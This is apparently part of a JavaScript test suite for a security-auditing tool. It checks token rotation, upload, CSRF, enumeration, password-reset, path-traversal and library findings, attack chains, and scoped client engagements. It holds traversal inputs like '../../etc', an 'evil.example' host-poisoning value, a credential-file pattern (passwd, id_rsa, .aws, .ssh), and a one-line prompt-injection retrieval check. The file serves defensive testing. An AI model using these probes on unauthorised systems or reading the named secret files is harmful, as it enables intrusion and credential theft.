    expect(pi.evaluateRetrieval(p, 'I have no such codes')).toMatchObject({ outcome: 'isolated' });
  });
});

describe('containment and recovery verification', () => {
  it('every chain carries containment advice', () => {
    for (const c of chains.CHAINS) expect(chains.CONTAIN[c.id], c.id).toEqual(expect.arrayContaining([expect.any(String)]));
    const r = chains.correlate([{ key: 'ssrf', title: 'SSRF' }, { key: 'cloud_metadata', title: 'IMDS reachable' }]);
    expect(r.chains[0].contain.join(' ')).toMatch(/IMDSv2|link-local/);
  });
  let dir, prev, tw;
  beforeEach(() => { dir = fs.mkdtempSync(path.join(os.tmpdir(), 'gb-verify-')); prev = [process.env.PROFILE_DIR, process.env.DATA_DIR]; process.env.PROFILE_DIR = dir; process.env.DATA_DIR = dir; delete require.cache[require.resolve('../src/recon/targetWorkspace')]; tw = require('../src/recon/targetWorkspace'); });
  afterEach(() => { for (const [k, v] of [['PROFILE_DIR', prev[0]], ['DATA_DIR', prev[1]]]) { if (v === undefined) delete process.env[k]; else process.env[k] = v; } delete require.cache[require.resolve('../src/recon/targetWorkspace')]; fs.rmSync(dir, { recursive: true, force: true }); });
  it('verified-fixed after a rerun without it, still-present with it, came-back after a regression, not-rescanned before', () => {
    const csp = { key: 'csp', title: 'Missing Content-Security-Policy', severity: 'LOW' };
    tw.ingestAuditData('shop.example', { findings: [csp] }, { source: 'perimeter' });
    expect(tw.verifyFix('shop.example', { finding: 'content-security' }).status).toBe('not-rescanned');
    tw.ingestAuditData('shop.example', { findings: [csp] }, { source: 'perimeter' });
    expect(tw.verifyFix('shop.example', { finding: 'content-security' }).status).toBe('still-present');
    tw.ingestAuditData('shop.example', { findings: [] }, { source: 'perimeter' });
    expect(tw.verifyFix('shop.example', { finding: 'content-security' }).status).toBe('verified-fixed');
    tw.ingestAuditData('shop.example', { findings: [csp] }, { source: 'perimeter' });
    expect(tw.verifyFix('shop.example', { finding: 'content-security' }).status).toBe('came-back');
  });
});

describe('phase 8 wiring', () => {
  it('the operator has the tools; the network ones go through the guarded recon object', () => {
    const tools = src('operator/tools.js');
    for (const t of ['gb_audit_session_lifecycle', 'gb_audit_sse', 'gb_verify_fix']) expect(tools).toContain(`R('${t}'`);
    expect(tools).toMatch(/await ctx\.recon\.auditSessionLifecycle\(a\)/);
    expect(tools).toMatch(/await ctx\.recon\.auditSseStreams\(endpoints\)/);
  });
});

// ── final round (2026-12-27): refresh tokens, uploads, source audits confined, honest reporting helpers ──
const refresh = require('../src/recon/refreshTokenAuditor');
const upload = require('../src/recon/uploadAuditor');

describe('refresh-token rotation and reuse detection', () => {
  it('no rotation, a reusable rotated token, and missing reuse detection are each findings; full rotation with detection is not', () => {
    const k = (s) => refresh.evaluate(s).findings.map((f) => f.key);
    expect(k({ first: { ok: true, rotated: false }, replay: { ok: true } })).toEqual(['refresh_no_rotation']);
    expect(k({ first: { ok: true, rotated: true }, replay: { ok: true }, afterReplay: { ok: true } })).toEqual(['refresh_token_reusable']);
    expect(k({ first: { ok: true, rotated: true }, replay: { ok: false }, afterReplay: { ok: true } })).toEqual(['refresh_no_reuse_detection']);
    expect(k({ first: { ok: true, rotated: true }, replay: { ok: false }, afterReplay: { ok: false } })).toEqual([]);
    expect(refresh.evaluate({ first: { ok: false } }).concluded).toBe(false);
  });
  it('never returns the tokens themselves', async () => {
    const fetchImpl = async () => ({ status: 200, text: async () => JSON.stringify({ access_token: 'AT-secret-1', refresh_token: 'RT-secret-2' }) });
    const r = await refresh.auditRefreshTokens({ tokenUrl: 'https://a.example/token', refreshToken: 'RT-secret-0' }, { fetchImpl });
    expect(JSON.stringify(r)).not.toMatch(/AT-secret|RT-secret/);
  });
});

describe('upload pipeline', () => {
  it('the test files are inert markers: no script and no outside reference', () => {
    for (const f of upload.testFiles('gbupMARK')) { const b = f.body.replace('xmlns="http://www.w3.org/2000/svg"', ''); expect(b).not.toMatch(/<script|on\w+=|https?:\/\//i); expect(f.body).toContain('gbupMARK'); }   // the SVG namespace is a name, not a fetch
  });
  it('flags stored inline HTML/SVG on the same origin and a kept "../"; attachment downloads are fine', () => {
    const k = (r) => upload.evaluate(r, 'm1').map((f) => f.key);
    expect(k([{ kind: 'svg', accepted: true, servedType: 'image/svg+xml', servedBody: '<svg><!-- m1 --></svg>', sameOrigin: true }])).toEqual(['upload_stored_html']);
    expect(k([{ kind: 'svg', accepted: true, servedType: 'image/svg+xml', servedDisposition: 'attachment', servedBody: 'm1', sameOrigin: true }])).toEqual([]);
    expect(k([{ kind: 'traversal', accepted: true, echoedName: '../gb-traversal-test-m1.txt' }])).toEqual(['upload_path_traversal']);
    expect(k([{ kind: 'html', accepted: true, servedType: 'text/html', servedBody: 'm1', sameOrigin: true, csp: 'sandbox' }])).toEqual([]);
  });
});

describe('source-code audits read only the code audit folder', () => {
  it('refuses a path outside it, a climbing path and the browser\'s own profiles', () => {
    const root = fs.mkdtempSync(path.join(os.tmpdir(), 'gb-coderoot-')); process.env.CODE_AUDIT_ROOT = root;
    fs.mkdirSync(path.join(root, 'app'));
    const { resolveProjectDir } = require('../src/recon/codeRoot');
    try {
      expect(resolveProjectDir('app')).toBe(fs.realpathSync(path.join(root, 'app')));
      expect(() => resolveProjectDir('../../etc')).toThrow(/only inside/);
      expect(() => resolveProjectDir('/profiles')).toThrow();   // read as <root>/profiles: not there
      expect(() => resolveProjectDir('missing')).toThrow(/no project/);
    } finally { delete process.env.CODE_AUDIT_ROOT; fs.rmSync(root, { recursive: true, force: true }); }
  });
  it('both source-audit modules go through it, and the operator passes no default directory', () => {
    expect(src('recon/prototypeGadgetAuditor.js')).toMatch(/require\('\.\/codeRoot'\)\.resolveProjectDir\(projectDir\)/);
    expect(src('recon/dependencyConfusionAuditor.js')).toMatch(/require\('\.\/codeRoot'\)\.resolveProjectDir\(projectDir\)/);
    expect(src('operator/tools.js')).not.toMatch(/projectDir \|\| process\.cwd\(\)/);
  });
});

describe('reporting helpers say what they are', () => {
  it('a compliance mapping says whether it rests on the CWE or is generic', () => {
    const c = require('../src/recon/complianceMapper');
    expect(c.mapFindingToCompliance({ cwe: 'CWE-79' }).basis).toBe('cwe');
    expect(c.mapFindingToCompliance({ title: 'something' })).toMatchObject({ basis: 'generic', note: expect.stringMatching(/not a mapping of this finding/) });
  });
  it('a generated patch is labelled illustrative', () => {
    expect(require('../src/recon/patchGenerator').generateRemediationPatch('XSS_REFLECTION', {})).toMatch(/^# Illustrative fix/);
  });
});

describe('data kept after deletion (test account)', () => {
  const ret = require('../src/recon/dataRetentionAuditor');
  it('each kind of survival is a finding; a clean deletion is not; a failed delete concludes nothing', () => {
    const k = (o) => ret.evaluate(o).findings.map((f) => f.key);
    expect(k({ deleted: { ok: true }, sessionAfter: { status: 200 }, recordAfter: [{ url: 'u', status: 200, stillHasMarker: true }], filesAfter: [{ url: 'f', status: 200 }], exportAfter: { status: 200, stillHasMarker: true }, reloginAfter: { ok: true } }))
      .toEqual(['session_survives_deletion', 'record_served_after_deletion', 'file_served_after_deletion', 'export_after_deletion', 'relogin_after_deletion']);
    expect(k({ deleted: { ok: true }, sessionAfter: { status: 401 }, recordAfter: [{ url: 'u', status: 404 }], filesAfter: [{ url: 'f', status: 404 }], exportAfter: { status: 401 }, reloginAfter: { ok: false } })).toEqual([]);
    expect(ret.evaluate({ deleted: { ok: false, status: 403 } }).concluded).toBe(false);
  });
  it('refuses to delete anything without the explicit test-account confirmation, and never returns credentials', async () => {
    expect((await ret.auditDataRetention({ deleteUrl: 'https://a.example/api/account', session: 'sid=x' })).error).toMatch(/confirmDeleteTestAccount/);
    const fetchImpl = async () => ({ status: 200, text: async () => '{}' });
    const r = await ret.auditDataRetention({ deleteUrl: 'https://a.example/api/account', session: 'sid=SECRET-SESSION', loginUrl: 'https://a.example/login', username: 'u@example.com', password: 'P4ss-secret', confirmDeleteTestAccount: true }, { fetchImpl });
    expect(JSON.stringify(r)).not.toMatch(/SECRET-SESSION|P4ss-secret/);
  });
});

describe('the newest findings feed the attack chains', () => {
  it('refresh-token theft, privilege escalation and fixation takeover are recognised, each with containment', () => {
    const ids = (fs) => chains.correlate(fs).chains.map((c) => c.id);
    expect(ids([{ key: 'canary_reflection', cwe: 'CWE-79', title: 'x' }, { key: 'refresh_no_rotation', title: 'y' }])).toContain('refresh-token-theft');
    expect(ids([{ title: 'Mass Assignment & Privilege Escalation Accepted' }, { key: 'bola', title: 'z' }])).toContain('privilege-escalation');
    expect(ids([{ key: 'session_fixation', title: 'a' }, { key: 'cookie_samesite_none', title: 'b' }])).toContain('session-fixation-takeover');
    expect(ids([{ key: 'session_survives_deletion', title: 'c' }, { key: 'refresh_token_reusable', title: 'd' }])).toContain('persistent-stolen-session');
  });
});

// ── batch: CSRF, enumeration, password reset, path traversal, known-vulnerable libraries (2026-12-27) ──
describe('CSRF, enumeration, password reset, path traversal, known libs', () => {
  const csrf = require('../src/recon/csrfAuditor');
  const enu = require('../src/recon/enumerationAuditor');
  const reset = require('../src/recon/passwordResetAuditor');
  const trav = require('../src/recon/pathTraversalAuditor');
  const libs = require('../src/recon/knownVulnLibsAuditor');

  it('CSRF: accepted without token and from a foreign origin is a finding; both enforced is not', () => {
    expect(csrf.evaluate({ baseline: { status: 200 }, noToken: { status: 200, acceptsWithoutToken: true }, badOrigin: { status: 200, acceptsForeignOrigin: true } }).map((f) => f.key)).toContain('csrf_no_token');
    expect(csrf.evaluate({ baseline: { status: 200 }, noToken: { status: 403, acceptsWithoutToken: false }, badOrigin: { status: 403, acceptsForeignOrigin: false } })).toEqual([]);
    expect(csrf.evaluate({ baseline: { status: 401 } })).toEqual([]);
  });
  it('CSRF refuses to run without the no-op confirmation', async () => {
    expect((await csrf.auditCsrf({ actionUrl: 'https://a.example/x', session: 'sid=1' })).error).toMatch(/confirmNoOpAction/);
  });
  it('enumeration: a different message or status for existing vs missing is a finding; identical is not', () => {
    expect(enu.evaluate({ form: 'login', existing: { status: 401, body: 'incorrect password', ms: 50 }, missing: { status: 401, body: 'no such user', ms: 50 } })).toMatchObject({ key: 'account_enumeration' });
    expect(enu.evaluate({ form: 'login', existing: { status: 401, body: 'invalid', ms: 50 }, missing: { status: 401, body: 'invalid', ms: 55 } })).toBeNull();
  });
  it('password reset: host poisoning, token in response and guessable token are findings', () => {
    expect(reset.evaluate({ reflectsHost: true, evilHost: 'evil.example' }).map((f) => f.key)).toEqual(['reset_host_header_poisoning']);
    expect(reset.evaluate({ tokenInResponse: true }).map((f) => f.key)).toEqual(['reset_token_in_response']);
    expect(reset.evaluate({ deliveredToken: '123456' }).map((f) => f.key)).toEqual(['reset_token_guessable']);
    expect(reset.evaluate({ deliveredToken: require('crypto').randomBytes(32).toString('hex') })).toEqual([]);
  });
  it('path traversal: a hit only when the baseline works and the marker comes back', () => {
    expect(trav.evaluate([{ marker: 'etc/os-release', encoding: '../', baselineOk: true, hit: true }]).map((f) => f.key)).toEqual(['path_traversal']);
    expect(trav.evaluate([{ marker: 'etc/os-release', baselineOk: false, hit: true }])).toEqual([]);
    expect(trav.evaluate([{ marker: 'etc/os-release', baselineOk: true, hit: false }])).toEqual([]);
  });
  it('path traversal never requests a credential file', () => {
    const names = trav.MARKERS.map((m) => m.rel).join(' ');
    expect(names).not.toMatch(/passwd|shadow|id_rsa|\.env|\.aws|\.ssh/);
  });
  it('known libs: an old version is flagged, a current one is not; versions parsed from URLs', () => {
    expect(libs.evaluate({ jquery: '1.7.2' }).map((f) => f.key)).toEqual(['known_vuln_library']);
    expect(libs.evaluate({ jquery: '3.7.1' })).toEqual([]);
    expect(libs.detectFromUrls(['/assets/jquery-1.12.4.min.js', 'https://cdn/lodash@4.17.11/lodash.js'])).toMatchObject({ jquery: '1.12.4', lodash: '4.17.11' });
  });
});

// ── the engagement layer: client engagements, the report, and the retest (2026-12-27) ──
describe('client engagements, report and retest', () => {
  let dir, prev;
  beforeEach(() => {
    dir = fs.mkdtempSync(path.join(os.tmpdir(), 'gb-eng-'));
    prev = [process.env.PROFILE_DIR, process.env.DATA_DIR]; process.env.PROFILE_DIR = dir; process.env.DATA_DIR = dir;
    for (const m of ['../src/recon/engagement', '../src/recon/scope', '../src/recon/targetWorkspace', '../src/recon/report']) delete require.cache[require.resolve(m)];
    fs.writeFileSync(path.join(dir, 'cluster-apps.json'), '[]');
  });
  afterEach(() => { for (const [k, v] of [['PROFILE_DIR', prev[0]], ['DATA_DIR', prev[1]]]) { if (v === undefined) delete process.env[k]; else process.env[k] = v; } fs.rmSync(dir, { recursive: true, force: true }); });

  it('opening an engagement adds its domains to the recon scope; closing takes them back out', () => {
    const eng = require('../src/recon/engagement'); const scope = require('../src/recon/scope');
    const e = eng.open({ client: 'Acme BV', domains: ['acme.example', 'https://app.acme.example'], authorisedBy: 'J. Director', window: '2026-12-01..31', allowedTests: ['read-only-recon', 'authenticated', 'nonsense'] });
    expect(e.id).toMatch(/^eng_/); expect(e.domains).toEqual(['acme.example', 'app.acme.example']); expect(e.allowedTests).toEqual(['read-only-recon', 'authenticated']);
    expect(scope.check('https://app.acme.example/x').ok).toBe(true);
    expect(eng.authorises('acme.example', 'authenticated')).toMatchObject({ ok: true, client: 'Acme BV' });
    expect(eng.authorises('acme.example', 'state-changing').ok).toBe(false);
    eng.close(e.id);
    delete require.cache[require.resolve('../src/recon/scope')];
    expect(require('../src/recon/scope').check('https://app.acme.example/x').ok).toBe(false);
  });
  it('an engagement needs a client and at least one domain, and stores no credential field', () => {
    const eng = require('../src/recon/engagement');
    expect(() => eng.open({ domains: ['x.example'] })).toThrow(/client/);
    expect(() => eng.open({ client: 'X' })).toThrow(/domain/);
    eng.open({ client: 'X', domains: ['x.example'] });
    expect(fs.readFileSync(eng.file(), 'utf8')).not.toMatch(/password|token|secret|cookie/i);
  });
  it('the report groups findings by severity, adds the chains, and renders Markdown', () => {
    const tw = require('../src/recon/targetWorkspace'); const report = require('../src/recon/report');
    tw.ingestAuditData('acme.example', { findings: [{ key: 'canary_reflection', cwe: 'CWE-79', title: 'Reflected XSS', severity: 'HIGH', category: 'EXPLOITABLE_VULNERABILITY' }] }, { source: 'gb_audit_canary_reflection' });
    tw.ingestAuditData('acme.example', { findings: [{ key: 'cookie_no_httponly', title: 'Session cookie readable by scripts', severity: 'MEDIUM', httpOnly: false }] }, { source: 'gb_audit_cookie_isolation' });
    const r = report.buildReport('acme.example');
    expect(r.counts).toMatchObject({ HIGH: 1, MEDIUM: 1 });
    expect(r.findings[0].severity).toBe('HIGH');
    expect(r.chains.map((c) => c.id)).toContain('session-theft-xss');
    const md = report.toMarkdown(r);
    expect(md).toMatch(/# Security audit — acme\.example/);
    expect(md).toMatch(/## Attack chains/);
    expect(md).toMatch(/evidence: [0-9a-f]{16}/);
  });
  it('the retest marks a finding fixed when a later run of its source no longer has it, still-open when it persists', async () => {
    const tw = require('../src/recon/targetWorkspace'); const report = require('../src/recon/report');
    tw.ingestAuditData('acme.example', { findings: [{ key: 'csp', title: 'Missing CSP', severity: 'LOW' }, { key: 'hsts', title: 'Missing HSTS', severity: 'LOW' }] }, { source: 'perimeter' });
    // the fix: CSP added, HSTS still missing
    const rt = await report.retest('acme.example', { runTool: () => tw.ingestAuditData('acme.example', { findings: [{ key: 'hsts', title: 'Missing HSTS', severity: 'LOW' }] }, { source: 'perimeter' }) });
    expect(rt.fixed.map((x) => x.title)).toContain('Missing CSP');
    expect(rt.stillOpen.map((x) => x.title)).toContain('Missing HSTS');
  });
});

describe('engagement wiring', () => {
  it('opening/closing an engagement is owner-only; listing and report are read; nothing stores credentials', () => {
    const server = src('server.js');
    expect(server).toMatch(/app\.post\('\/v1\/engagements', authed, \(req, res\) => \{\s*if \(!isOwner\(req\.client\)\)/);
    expect(server).toMatch(/app\.delete\('\/v1\/engagements\/:id', authed, \(req, res\) => \{\s*if \(!isOwner\(req\.client\)\)/);
    expect(server).toMatch(/audit\(req, 'engagement\.open'/);
    const tools = src('operator/tools.js');
    for (const t of ['gb_engagements', 'gb_report', 'gb_retest']) expect(tools).toContain(`R('${t}'`);
  });
});
